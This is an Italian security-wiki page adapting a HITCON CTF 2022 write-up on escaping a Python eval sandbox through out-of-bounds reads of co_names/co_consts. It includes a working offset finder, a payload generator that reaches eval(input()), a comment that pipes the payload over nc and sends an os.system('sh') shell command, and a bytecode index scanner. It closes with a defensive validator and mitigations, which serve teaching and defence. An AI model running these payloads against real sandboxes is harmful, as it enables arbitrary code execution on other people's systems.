# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>Lettura fuori dai limiti dell'opcode LOAD_NAME / LOAD_CONST

{{#include ../../../banners/hacktricks-training.md}}

Questa pagina adatta il writeup originale di Splitline per HITCON CTF 2022 «V O I D» e la relativa catena di exploit.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>In breve <a href="#tldr-2" id="tldr-2"></a>

Un operando di `LOAD_NAME` o `LOAD_CONST` può leggere oltre una tupla `co_names` o `co_consts` accorciata deliberatamente. In questa sfida si usano nomi fittizi irraggiungibili finché una voce vicina non contiene un attributo utile, come `__getattribute__`.<sup>[[1]](#references)</sup>

Il payload restante riutilizza il nome recuperato per creare un'evasione dalla sandbox.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>Panoramica <a href="#overview-1" id="overview-1"></a>

Il wrapper della sfida è breve e compila un'espressione prima di valutarla:<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

L'input viene compilato in un oggetto codice Python, poi il wrapper sostituisce `co_consts` e `co_names` con tuple vuote prima di chiamare `eval`.<sup>[[1]](#references)[[5]](#references)</sup>

Qualsiasi istruzione generata che continui a indicizzare una di queste tabelle può mandare in crash l'interprete o esporre un puntatore a un oggetto adiacente, a seconda della build.<sup>[[1]](#references)</sup>

### Lettura fuori dai limiti <a href="#out-of-bound-read" id="out-of-bound-read"></a>

Come si verifica il segfault?

Per un'espressione di lista come `[a, b, c]`, il compilatore genera istruzioni `LOAD_NAME` con operandi consecutivi:<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

Se `co_names` viene sostituita con `()`, il bytecode mantiene comunque `LOAD_NAME 2`; un accesso alla tupla senza controlli può quindi recuperare un puntatore esterno alla tupla invece di sollevare `IndexError`.<sup>[[1]](#references)[[3]](#references)</sup>

Qui le primitive fondamentali sono `LOAD_NAME` e `LOAD_CONST`: i loro operandi interi selezionano rispettivamente le voci di `co_names` e `co_consts`.<sup>[[1]](#references)[[2]](#references)</sup>

Nel dispatch di CPython, `LOAD_CONST` recupera la voce selezionata della tupla e la inserisce nello stack; le build di rilascio usano un accessore della tupla senza controlli:<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

Prova operandi crescenti di `LOAD_NAME` sull'interprete di destinazione per individuare le voci utili. Splitline ha osservato offset utili superiori a 700 nell'ambiente della sfida, ma la disposizione dipende dalla build; un debugger può aiutare a esaminare la memoria circostante.<sup>[[1]](#references)</sup>

### Generazione dell'exploit <a href="#generating-the-exploit" id="generating-the-exploit"></a>

Una volta trovato un nome utile a un certo offset, inserisci la ricerca fuori dai limiti in un'espressione irraggiungibile e fai riferimento allo stesso slot di `co_names` da un accesso a un attributo raggiungibile.<sup>[[1]](#references)</sup>

Per esempio, se l'offset 5 restituisce `__getattribute__`, mantieni quel nome nello slot 5 mentre il ramo falso esegue la ricerca utile:<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> Il testo recuperato non deve necessariamente essere `__getattribute__`; nello slot può essere inserito qualsiasi identificatore utile al payload.<sup>[[1]](#references)</sup>

Il compilatore riutilizza uno slot di `co_names` per le occorrenze ripetute dello stesso nome, come mostra il disassemblaggio:<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

Poiché anche `LOAD_ATTR` risolve il nome tramite `co_names`, il ramo raggiungibile può riutilizzare quello slot; gli operandi impacchettati nelle versioni più recenti di CPython sono descritti nelle note sulle versioni qui sotto.<sup>[[1]](#references)[[2]](#references)</sup>

È possibile sintetizzare piccoli interi non negativi da espressioni booleane senza usare costanti:<sup>[[1]](#references)</sup>

- 0: no \[\[]]
- 1: no \[]
- 2: (no \[]) + (no \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>Script di exploit <a href="#exploit-script-1" id="exploit-script-1"></a>

L’exploit originale usava nomi anziché costanti per rispettare il limite di lunghezza della challenge.<sup>[[1]](#references)</sup>

Questo helper esamina gli offset dei nomi candidati creando un oggetto code con una tupla `co_names` vuota.<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

Il generatore qui sotto associa gli offset recuperati ai nomi e produce il payload a livello di sorgente.<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

A grandi linee, il payload generato recupera i globali di una funzione, ricava `builtins` e chiama `eval(input())`.<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>Note sulle versioni e opcode interessati (Python 3.11–3.13)

- In CPython 3.11–3.13, le istruzioni continuano a usare operandi interi per indicizzare le tabelle di costanti e nomi dell’oggetto code. Se una delle due tuple è più corta dell’indice a cui si fa riferimento, un accesso non verificato può leggere un puntatore all’oggetto adiacente e causare un crash o agire su di esso; il comportamento esatto dipende dalla build dell’interprete.<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti` e (dalla 3.12) `RETURN_CONST consti` leggono `co_consts[consti]`.<sup>[[2]](#references)</sup>
  - Gli opcode che usano direttamente la tabella dei nomi includono `LOAD_NAME`, `STORE_NAME`, `DELETE_NAME`, `STORE_GLOBAL`, `DELETE_GLOBAL`, `IMPORT_NAME`, `IMPORT_FROM`, `STORE_ATTR`, `DELETE_ATTR`, e (dalla 3.12) `LOAD_FROM_DICT_OR_GLOBALS`.<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` e `LOAD_ATTR namei` usano `co_names[namei >> 1]`; il bit meno significativo controlla il comportamento NULL/metodo documentato. (Dalla 3.12) `LOAD_SUPER_ATTR namei` usa `co_names[namei >> 2]` e codifica due flag nei bit meno significativi.<sup>[[2]](#references)</sup>
- Python 3.11 e versioni successive hanno introdotto cache adattive/inline che aggiungono voci `CACHE` nascoste tra le istruzioni. Il bytecode creato manualmente deve tenerne conto nella costruzione di `co_code`.<sup>[[2]](#references)</sup>

Implicazione pratica: il layout del bytecode e gli offset recuperati dipendono dalla versione e dalla build. Prima di farvi affidamento, verifica la tecnica e qualsiasi payload generato con la versione CPython di destinazione.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>Scanner rapido per indici OOB utili (compatibile con 3.11+/3.12+)

Se preferisci cercare direttamente oggetti interessanti nel bytecode anziché nel codice sorgente di alto livello, puoi generare oggetti code minimi e provare gli indici con la forza bruta. L’helper qui sotto inserisce le cache inline secondo i metadati `dis` dell’interprete di destinazione.<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

Note
- Per esaminare i nomi, sostituisci `LOAD_CONST` con `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR` e adatta l’uso dello stack e l’operando impacchettato per l’opcode di destinazione.<sup>[[2]](#references)</sup>
- Se necessario, usa `EXTENDED_ARG` o più byte di `arg` per raggiungere indici >255. Questo helper emette solo il byte meno significativo dell’operando, quindi per indici più grandi occorre costruire i byte grezzi o usare più caricamenti.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>Schema minimo di RCE basato solo sul bytecode (OOB di co_consts → builtins → eval/input)

Una volta individuato un indice di `co_consts` che risolve nel modulo builtins, puoi ricostruire `eval(input())` senza `co_names` manipolando lo stack. Il materiale ufficiale di B01lers CTF 2024 `awpcode` documenta lo stesso schema di lettura OOB.<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

Questo approccio basato solo sullo stack è utile quando una challenge ti dà il controllo diretto di `co_code`, imponendo `co_consts=()` e `co_names=()`; evita i trucchi a livello di sorgente e può mantenere piccoli i payload usando operazioni dello stack del bytecode e costruttori di tuple.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>Controlli difensivi e mitigazioni per le sandbox

Se scrivi una sandbox Python che compila o valuta codice non attendibile, non fare affidamento su CPython per controllare i limiti degli indici delle tuple usati dal bytecode. Convalida gli oggetti codice prima di eseguirli.<sup>[[2]](#references)[[3]](#references)</sup>

Validatore pratico (rifiuta gli accessi fuori dai limiti a co_consts/co_names).<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

Altre possibili mitigazioni
- Non consentire l’uso arbitrario di `CodeType.replace(...)` su input non attendibili oppure aggiungi controlli strutturali rigorosi sull’oggetto codice risultante.
- Valuta di eseguire il codice non attendibile in un processo separato con sandbox a livello di sistema operativo (seccomp, job object, container), invece di fare affidamento sulla semantica di CPython.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Writeup di Splitline per HITCON CTF 2022 «V O I D» (origine di questa tecnica e panoramica della catena di exploit)](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Documentazione di Python 3.13 per `dis` (indici del bytecode, operandi dei nomi impacchettati e cache inline)](https://docs.python.org/3.13/library/dis.html)
- [3] [Macro di accesso alle tuple di CPython 3.13.5 (`GETITEM`)](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [Writeup della challenge `awpcode` di B01lers CTF 2024 (CygnusX)](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [API C di Python: oggetti codice](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
